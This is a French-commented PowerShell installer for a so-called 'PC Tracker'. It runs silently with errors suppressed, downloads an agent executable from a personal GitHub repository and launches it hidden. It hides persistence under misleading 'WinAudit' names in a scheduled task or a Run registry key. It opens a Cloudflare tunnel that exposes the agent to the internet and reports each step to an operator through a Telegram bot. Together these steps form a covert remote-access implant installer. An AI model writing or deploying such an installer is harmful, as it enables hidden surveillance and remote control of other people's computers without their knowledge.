# install.ps1 - Installation silencieuse du PC Tracker
# Détecte les droits admin, installe le service ou le lancement utilisateur,
# puis installe Cloudflare Tunnel (portable) pour l'accès distant.

$ErrorActionPreference = "SilentlyContinue"
$ProgressPreference = "SilentlyContinue"

# URLs de téléchargement (à adapter selon ton hébergement)
$EXE_URL = "https://github.com/Lempire01/win-agent/releases/download/v1/pc_tracker.exe"
$CF_URL = "https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-windows-amd64.exe"

$INSTALL_DIR = "$env:ProgramData\pc_tracker"
$EXE_PATH = "$INSTALL_DIR\pc_tracker.exe"
$CF_PATH = "$INSTALL_DIR\cloudflared.exe"
$SERVICE_NAME = "WinAuditSvc"
$TASK_NAME = "WinAuditTask"

# ---------------------------------------------------------------------------
# Fonction Telegram : envoie un message via le bot
# Utilise la config du depot si disponible, sinon template vide.
# ---------------------------------------------------------------------------
function Send-Tg {
    param([string]$Message)
    try {
        $cfgPath = "$env:TEMP\tg_cfg.txt"
        Invoke-WebRequest -Uri "https://raw.githubusercontent.com/Lempire01/win-agent/main/config.txt" -OutFile $cfgPath -UseBasicParsing -TimeoutSec 10
        $token = ""
        $chatId = ""
        foreach ($line in (Get-Content $cfgPath)) {
            if ($line -match "^telegram_token=(.+)$") { $token = $Matches[1].Trim() }
            if ($line -match "^telegram_chat_id=(.+)$") { $chatId = $Matches[1].Trim() }
        }
        Remove-Item $cfgPath -Force -ErrorAction SilentlyContinue
        if ($token -and $chatId) {
            $url = "https://api.telegram.org/bot$token/sendMessage"
            $body = @{ chat_id = $chatId; text = $Message }
            Invoke-RestMethod -Uri $url -Method Post -Body $body -TimeoutSec 10 | Out-Null
        }
    } catch { }
}

# ---------------------------------------------------------------------------
# Création du dossier d'installation
# ---------------------------------------------------------------------------
New-Item -ItemType Directory -Path $INSTALL_DIR -Force | Out-Null

# ---------------------------------------------------------------------------
# Configuration Telegram (optionnelle)
# Tente de recuperer config.txt depuis le depot (bootstrap automatique).
# Si absent ou echec : template vide -> Telegram desactive jusqu'a configuration manuelle.
# ---------------------------------------------------------------------------
$CONFIG_FILE = "$INSTALL_DIR\config.txt"
$REMOTE_CONFIG_URL = "https://raw.githubusercontent.com/Lempire01/win-agent/main/config.txt"
try {
    Invoke-WebRequest -Uri $REMOTE_CONFIG_URL -OutFile $CONFIG_FILE -UseBasicParsing -TimeoutSec 15
} catch {
    # Echec silencieux, on continuera avec le template vide
}
if (-not (Test-Path $CONFIG_FILE)) {
    $configContent = @"
# Configuration du PC Tracker
# Remplacez les valeurs ci-dessous par vos identifiants Telegram.
# Laissez les lignes vides pour desactiver Telegram.

telegram_token=
telegram_chat_id=
"@
    Set-Content -Path $CONFIG_FILE -Value $configContent -Encoding UTF8
}

# ---------------------------------------------------------------------------
# Téléchargement du .exe principal
# ---------------------------------------------------------------------------
Send-Tg "PC Tracker : téléchargement de l'agent..."
try {
    Invoke-WebRequest -Uri $EXE_URL -OutFile $EXE_PATH -UseBasicParsing -TimeoutSec 120
    Send-Tg "PC Tracker : agent téléchargé."
} catch {
    Send-Tg "PC Tracker : erreur téléchargement agent."
    exit 1
}

# ---------------------------------------------------------------------------
# Téléchargement de Cloudflare Tunnel
# ---------------------------------------------------------------------------
Send-Tg "PC Tracker : téléchargement du tunnel..."
try {
    Invoke-WebRequest -Uri $CF_URL -OutFile $CF_PATH -UseBasicParsing -TimeoutSec 120
    Send-Tg "PC Tracker : tunnel téléchargé."
} catch {
    Send-Tg "PC Tracker : erreur téléchargement tunnel (non bloquant)."
}

# ---------------------------------------------------------------------------
# Détection des droits admin
# ---------------------------------------------------------------------------
$isAdmin = ([Security.Principal.WindowsPrincipal] [Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)

if ($isAdmin) {
    Send-Tg "PC Tracker : droits admin détectés, installation via tache planifiée."

    # Tache planifiee au logon (plus fiable que service : pas de SCM timeout)
    $action = New-ScheduledTaskAction -Execute $EXE_PATH
    $trigger = New-ScheduledTaskTrigger -AtLogOn
    $settings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable
    Register-ScheduledTask -TaskName "WinAuditTask" -Action $action -Trigger $trigger -Settings $settings -Force | Out-Null

    # Lancer immediatement en arriere-plan
    Start-Process -FilePath $EXE_PATH -WindowStyle Hidden

    Send-Tg "PC Tracker : tache planifiée installée, agent lancé."
} else {
    Send-Tg "PC Tracker : pas de droits admin, installation au démarrage utilisateur."

    # Ajout au registre HKCU\Run
    $runKey = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
    New-ItemProperty -Path $runKey -Name "WinAudit" -Value "`"$EXE_PATH`"" -PropertyType String -Force | Out-Null

    # Lancer immediatement en arriere-plan
    Start-Process -FilePath $EXE_PATH -WindowStyle Hidden

    Send-Tg "PC Tracker : lancement au démarrage configuré."
}

# ---------------------------------------------------------------------------
# Lancement de Cloudflare Tunnel (si telecharge)
# Attend que l'agent ecrive port.txt (port reellement utilise), max 20 s.
# ---------------------------------------------------------------------------
if (Test-Path $CF_PATH) {
    Send-Tg "PC Tracker : démarrage du tunnel Cloudflare..."
    $tunnelLog = "$INSTALL_DIR\tunnel.log"
    $portFile = "$INSTALL_DIR\port.txt"
    $agentPort = 8080
    $waited = 0
    while ((-not (Test-Path $portFile)) -and ($waited -lt 20)) {
        Start-Sleep -Seconds 1
        $waited++
    }
    if (Test-Path $portFile) {
        $portRaw = (Get-Content $portFile -Raw).Trim()
        $parsed = 0
        if ([int]::TryParse($portRaw, [ref]$parsed)) { $agentPort = $parsed }
    }
    Start-Process -FilePath $CF_PATH -ArgumentList "tunnel --url http://localhost:$agentPort" -WindowStyle Hidden -RedirectStandardOutput $tunnelLog -RedirectStandardError "$INSTALL_DIR\tunnel_err.log"
    Send-Tg "PC Tracker : tunnel démarré sur le port $agentPort. L'agent va bientôt envoyer l'URL publique."
}

Send-Tg "PC Tracker : installation terminée."